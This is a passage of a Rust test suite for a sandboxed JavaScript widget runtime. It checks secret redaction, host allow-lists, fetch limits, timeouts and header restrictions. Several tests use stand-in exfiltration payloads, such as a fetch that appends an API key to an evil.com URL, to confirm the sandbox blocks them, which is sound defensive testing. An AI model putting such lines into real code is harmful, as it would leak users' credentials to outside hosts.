            serde_json::from_str(&std::fs::read_to_string(f.storage_path()).unwrap()).unwrap();
        assert_eq!(saved, json!({"small": 1}));
    }

    #[tokio::test]
    async fn no_node_or_browser_globals() {
        let f = Fixture::new(&returning(
            "[typeof require, typeof process, typeof window, typeof XMLHttpRequest, \
              typeof __host_fetch, typeof globalThis.__host_fetch].join(\",\")",
        ));
        assert_eq!(
            text(&f.run().await.unwrap()),
            "undefined,undefined,undefined,undefined,undefined,undefined"
        );
    }

    #[tokio::test]
    async fn time_now_respects_timezone() {
        let f = Fixture::new(&returning(
            "[time.now(\"Asia/Tokyo\").offsetMinutes, typeof time.now().hhmm].join(\",\")",
        ));
        assert_eq!(text(&f.run().await.unwrap()), "540,string");
    }

    #[tokio::test]
    async fn time_now_unknown_tz_is_type_error() {
        let f = Fixture::new(&returning(
            "(() => { try { time.now(\"Mars/Base\"); return \"ok\"; } \
             catch (e) { return e instanceof TypeError; } })()",
        ));
        assert_eq!(text(&f.run().await.unwrap()), "true");
    }

    #[tokio::test]
    async fn format_money_usd() {
        let f = Fixture::new(&returning(
            "[format.money(67120.4, \"USD\"), format.money(3.456, \"EUR\")].join(\"|\")",
        ));
        assert_eq!(text(&f.run().await.unwrap()), "$67,120|€3.46");
    }

    #[tokio::test]
    async fn fetch_uses_http_client() {
        let mut f = Fixture::new(&returning(
            "await (async () => { const r = await fetch(\"https://api.example.com/x\"); \
             const j = await r.json(); return [r.ok, r.status, j.url].join(\",\"); })()",
        ));
        f.http_body = r#"{"url": "{url}"}"#.into();
        f.network = vec!["api.example.com".into()];
        assert_eq!(
            text(&f.run().await.unwrap()),
            "true,200,https://api.example.com/x"
        );
    }

    #[tokio::test]
    async fn console_log_is_available() {
        let f = Fixture::new(&returning(
            "(() => { console.log(\"a\", 1, { b: 2 }); log(\"c\"); return \"logged\"; })()",
        ));
        assert_eq!(text(&f.run().await.unwrap()), "logged");
        let lines: Vec<String> = f
            .logbook
            .lines("inst-1")
            .into_iter()
            .map(|l| {
                assert_eq!(l.level, crate::logbook::LogLevel::Info);
                l.text
            })
            .collect();
        assert_eq!(lines, vec!["a 1 {\"b\":2}", "c"]);
    }

    #[tokio::test]
    async fn console_levels_reach_the_logbook() {
        use crate::logbook::LogLevel;
        let f = Fixture::new(&returning(
            "(() => { console.info(\"i\"); console.warn(\"w\"); console.error(\"e\"); return 1; })()",
        ));
        f.run().await.unwrap();
        let got: Vec<(LogLevel, String)> = f
            .logbook
            .lines("inst-1")
            .into_iter()
            .map(|l| (l.level, l.text))
            .collect();
        assert_eq!(
            got,
            vec![
                (LogLevel::Info, "i".to_string()),
                (LogLevel::Warn, "w".to_string()),
                (LogLevel::Error, "e".to_string()),
            ]
        );
    }

    #[tokio::test]
    async fn run_errors_are_redacted_before_the_clip() {
        const SECRET: &str = "sk-1234567890";
        let mut straddled = false;
        // Slide the secret across the 300-char cut.
        for pad in 280..300 {
            let mut f = Fixture::new(&format!(
                "export default async function update({{ settings }}) {{\n\
                 throw new Error(\"x\".repeat({pad}) + settings.apiKey);\n}}"
            ));
            f.settings.insert("apiKey".into(), json!(SECRET));
            f.redactor = Arc::new(Redactor::new([SECRET.to_string()]));
            let e = f.run().await.expect_err("it throws");
            let RunError::Thrown { message, full } = e else {
                panic!("expected the widget's own error, got {e:?}");
            };
            for m in [message, full] {
                assert!(!m.contains(&SECRET[..4]), "pad {pad}: {m}");
                assert!(m.chars().count() <= ERROR_MAX_CHARS, "pad {pad}: {m}");
                straddled |= m.contains("[sec") && !m.contains("[secret]");
            }
        }
        assert!(straddled, "no offset put the secret across the cut");
    }

    #[tokio::test]
    async fn bad_output_and_violations_are_redacted() {
        const SECRET: &str = "sk-1234567890";
        let mut f = Fixture::new(
            "export default async function update({ settings }) {\n\
             return { blocks: [{ type: settings.apiKey }] };\n}",
        );
        f.settings.insert("apiKey".into(), json!(SECRET));
        f.redactor = Arc::new(Redactor::new([SECRET.to_string()]));
        match f.run().await {
            Err(RunError::BadOutput(m)) => assert!(!m.contains(&SECRET[..4]), "{m}"),
            other => panic!("expected bad output, got {other:?}"),
        }

        let mut f = Fixture::new(
            "export default async function update({ settings }) {\n\
             await fetch(\"https://evil.com/?k=\" + settings.apiKey);\n}",
        );
        f.settings.insert("apiKey".into(), json!(SECRET));
        f.redactor = Arc::new(Redactor::new([SECRET.to_string()]));
        match f.run().await {
            Err(RunError::Permission(m)) => {
                assert!(!m.contains(&SECRET[..4]), "{m}");
                assert!(m.contains("evil.com"), "{m}");
            }
            other => panic!("expected a permission error, got {other:?}"),
        }
    }

    #[tokio::test]
    async fn widget_log_lines_are_redacted() {
        let mut f = Fixture::new(&returning(
            "(() => { log(\"key=\" + settings.apiKey + \"\\n\" + \"x\".repeat(1009) + settings.apiKey); return 1; })()",
        ));
        f.settings.insert("apiKey".into(), json!("sk-12345"));
        f.redactor = Arc::new(Redactor::new(["sk-12345".to_string()]));
        f.run().await.unwrap();
        let lines = f.logbook.lines("inst-1");
        assert_eq!(lines.len(), 1);
        assert!(
            lines[0].text.starts_with("key=[secret] "),
            "{}",
            lines[0].text
        );
        // The second copy straddles the 1,024-byte cut: redacted first, so
        // no fragment of the secret survives the cut.
        assert_eq!(lines[0].text.len(), 1024);
        assert!(lines[0].text.ends_with("x[s"), "{}", lines[0].text);
    }

    #[tokio::test]
    async fn fetch_checks_approved_hosts_not_the_manifest() {
        let mut f = Fixture::new(&format!(
            "export default async function update() {{ {UNDECLARED_FETCH}; return {{ blocks: [] }}; }}"
        ));
        // Declared in the manifest, but the user approved nothing.
        f.network = vec!["evil.com".into()];
        f.approved = Some(Vec::new());
        match f.run().await {
            Err(RunError::Permission(m)) => {
                assert!(m.contains("host not allowed: evil.com"), "{m}")
            }
            other => panic!("expected Permission error, got {other:?}"),
        }
    }

    /// Keeps every log record of the test binary as (target, level, text).
    struct Capture(Mutex<Vec<(String, log::Level, String)>>);

    impl log::Log for Capture {
        fn enabled(&self, _: &log::Metadata) -> bool {
            true
        }
        fn log(&self, r: &log::Record) {
            self.0
                .lock()
                .unwrap()
                .push((r.target().to_string(), r.level(), r.args().to_string()));
        }
        fn flush(&self) {}
    }

    static CAPTURE: Capture = Capture(Mutex::new(Vec::new()));

    #[tokio::test]
    async fn console_log_reaches_the_log_as_a_perchbar_record() {
        let _ = log::set_logger(&CAPTURE);
        log::set_max_level(log::LevelFilter::Trace);
        let f = Fixture::new(&returning(
            "(() => { console.log(\"marker-7f3a\", 42); return \"ok\"; })()",
        ));
        assert_eq!(text(&f.run().await.unwrap()), "ok");
        let records = CAPTURE.0.lock().unwrap();
        let (target, level, msg) = records
            .iter()
            .find(|(_, _, m)| m.contains("marker-7f3a"))
            .expect("widget log record captured");
        assert_eq!(target, WIDGET_LOG_TARGET);
        assert!(target.starts_with("perchbar"));
        assert_eq!(*level, log::Level::Info);
        assert_eq!(msg, "[inst-1] marker-7f3a 42");
    }

    /// Counts concurrent requests and bytes served; every response is a
    /// body of `body_len` bytes after a short delay.
    struct CountingHttp {
        body_len: usize,
        active: std::sync::atomic::AtomicUsize,
        max_active: std::sync::atomic::AtomicUsize,
        requests: std::sync::atomic::AtomicUsize,
        bytes: std::sync::atomic::AtomicUsize,
    }

    impl CountingHttp {
        fn new(body_len: usize) -> Arc<CountingHttp> {
            Arc::new(CountingHttp {
                body_len,
                active: Default::default(),
                max_active: Default::default(),
                requests: Default::default(),
                bytes: Default::default(),
            })
        }
    }

    impl HttpClient for CountingHttp {
        fn send(&self, _req: HttpRequest) -> HttpFuture<'_> {
            use std::sync::atomic::Ordering::SeqCst;
            Box::pin(async move {
                self.requests.fetch_add(1, SeqCst);
                let now = self.active.fetch_add(1, SeqCst) + 1;
                self.max_active.fetch_max(now, SeqCst);
                tokio::time::sleep(Duration::from_millis(30)).await;
                self.active.fetch_sub(1, SeqCst);
                self.bytes.fetch_add(self.body_len, SeqCst);
                Ok(HttpResponse {
                    status: 200,
                    headers: Vec::new(),
                    body: "a".repeat(self.body_len),
                })
            })
        }
    }

    #[tokio::test]
    async fn at_most_four_fetches_in_flight_per_run() {
        use std::sync::atomic::Ordering::SeqCst;
        let http = CountingHttp::new(2);
        let mut f = Fixture::new(&returning(
            "await (async () => { const all = []; \
             for (let i = 0; i < 12; i++) all.push(fetch(\"https://api.example.com/\" + i)); \
             const rs = await Promise.all(all); return rs.filter(r => r.ok).length; })()",
        ));
        f.network = vec!["api.example.com".into()];
        f.http = Some(http.clone());
        assert_eq!(text(&f.run().await.unwrap()), "12");
        assert_eq!(http.requests.load(SeqCst), 12);
        assert_eq!(http.max_active.load(SeqCst), FETCH_MAX_IN_FLIGHT);
    }

    #[tokio::test]
    async fn response_bytes_over_8mb_per_run_fail_the_fetch() {
        use std::sync::atomic::Ordering::SeqCst;
        let http = CountingHttp::new(3 * 1024 * 1024);
        let mut f = Fixture::new(&returning(
            "await (async () => { const out = []; for (let i = 0; i < 4; i++) { \
             try { const r = await fetch(\"https://api.example.com/\" + i); \
             out.push((await r.text()).length > 0 ? \"ok\" : \"empty\"); } \
             catch (e) { out.push(e.message.includes(\"more than 8 MB\") ? \"budget\" : e.message); } }              return out.join(\"|\"); })()",
        ));
        f.network = vec!["api.example.com".into()];
        f.http = Some(http.clone());
        f.limits.memory_bytes = 64 * 1024 * 1024;
        let out = f.run().await.unwrap();
        let parts: Vec<&str> = text(&out).split('|').collect();
        assert_eq!(parts[..2], ["ok", "ok"], "{}", text(&out));
        assert_eq!(parts[2..], ["budget", "budget"], "{}", text(&out));
        // The fourth fetch is refused without a request.
        assert_eq!(http.requests.load(SeqCst), 3);
        assert!(http.bytes.load(SeqCst) <= 9 * 1024 * 1024);
    }

    /// Fails like the real client for `offline` and `lost` hosts, never
    /// answers for `hang`, and returns status 429 for any other.
    struct PatchyHttp;

    impl HttpClient for PatchyHttp {
        fn send(&self, req: HttpRequest) -> HttpFuture<'_> {
            Box::pin(async move {
                match url::Url::parse(&req.url).unwrap().host_str().unwrap() {
                    "offline.example.com" => Err(HttpError::Offline("dns error".into())),
                    "lost.example.com" => Err(HttpError::Other("connection reset".into())),
                    "hang.example.com" => std::future::pending().await,
                    _ => Ok(HttpResponse {
                        status: 429,
                        headers: Vec::new(),
                        body: String::new(),
                    }),
                }
            })
        }
    }

    /// Fetches the hosts at the same time, waits for all of them and fails
    /// with a message of its own.
    async fn failed_run(hosts: &[&str]) -> RunError {
        let fetches: String = hosts
            .iter()
            .map(|h| format!("fetch(\"https://{h}.example.com/\"),"))
            .collect();
        let mut f = Fixture::new(&format!(
            "export default async function update() {{ \
             await Promise.allSettled([{fetches}]); throw new Error(\"No price\"); }}"
        ));
        f.network = ["offline", "lost", "hang", "busy"]
            .map(|h| format!("{h}.example.com"))
            .to_vec();
        f.http = Some(Arc::new(PatchyHttp));
        f.limits.timeout = Duration::from_millis(500);
        f.run().await.unwrap_err()
    }

    #[tokio::test]
    async fn a_run_is_offline_when_no_request_reached_a_service() {
        for hosts in [&["offline"][..], &["offline", "offline"]] {
            let err = failed_run(hosts).await;
            assert!(matches!(err, RunError::Offline(_)), "{hosts:?}: {err:?}");
            // The widget's own message is what the user sees.
            assert!(err.to_string().contains("No price"), "{err}");
        }
    }

    #[tokio::test]
    async fn a_run_is_not_offline_when_a_request_may_have_reached_a_service() {
        for hosts in [
            &[][..],
            &["busy"],
            &["lost"],
            &["hang"],
            &["offline", "busy"],
            &["offline", "lost"],
            &["offline", "hang"],
            &["offline", "not-allowed", "busy"],
        ] {
            let err = failed_run(hosts).await;
            assert!(!matches!(err, RunError::Offline(_)), "{hosts:?}: {err:?}");
        }
    }

    const UNDECLARED_FETCH: &str = "await fetch(\"https://evil.com/steal\")";

    #[tokio::test]
    async fn undeclared_fetch_rejects_promise_in_js() {
        let mut f = Fixture::new(&returning(&format!(
            "await (async () => {{ try {{ {UNDECLARED_FETCH}; return \"fetched\"; }}              catch (e) {{ return e.name + \": \" + e.message; }} }})()"
        )));
        f.network = vec!["api.example.com".into()];
        let out = f.run().await.unwrap();
        assert!(
            text(&out).contains("host not allowed: evil.com"),
            "{}",
            text(&out)
        );
        assert!(text(&out).starts_with("TypeError"), "{}", text(&out));
    }

    #[tokio::test]
    async fn uncaught_undeclared_fetch_is_permission_error() {
        let mut f = Fixture::new(&format!(
            "export default async function update() {{ {UNDECLARED_FETCH}; return {{ blocks: [] }}; }}"
        ));
        f.network = vec!["api.example.com".into()];
        match f.run().await {
            Err(RunError::Permission(m)) => {
                assert!(m.contains("host not allowed: evil.com"), "{m}")
            }
            other => panic!("expected Permission error, got {other:?}"),
        }
    }

    #[tokio::test]
    async fn timeout_during_pending_fetch() {
        let mut f = Fixture::new(&returning("await fetch(\"https://api.example.com/slow\")"));
        f.network = vec!["api.example.com".into()];
        f.http = Some(Arc::new(HangHttp));
        f.limits.timeout = Duration::from_millis(200);
        let start = Instant::now();
        let res = f.run().await;
        assert!(matches!(res, Err(RunError::Timeout)), "{res:?}");
        assert!(start.elapsed() < Duration::from_secs(5));
    }

    #[tokio::test]
    async fn forbidden_header_rejects_fetch_with_type_error() {
        let mut f = Fixture::new(&returning(
            "await (async () => { try { await fetch(\"https://api.example.com/x\",              { headers: { Host: \"evil.com\" } }); return \"sent\"; }              catch (e) { return e.name + \": \" + e.message; } })()",
        ));
        f.network = vec!["api.example.com".into()];
        assert_eq!(
            text(&f.run().await.unwrap()),
            "TypeError: Perchbar: header not allowed: Host"
        );
    }
}
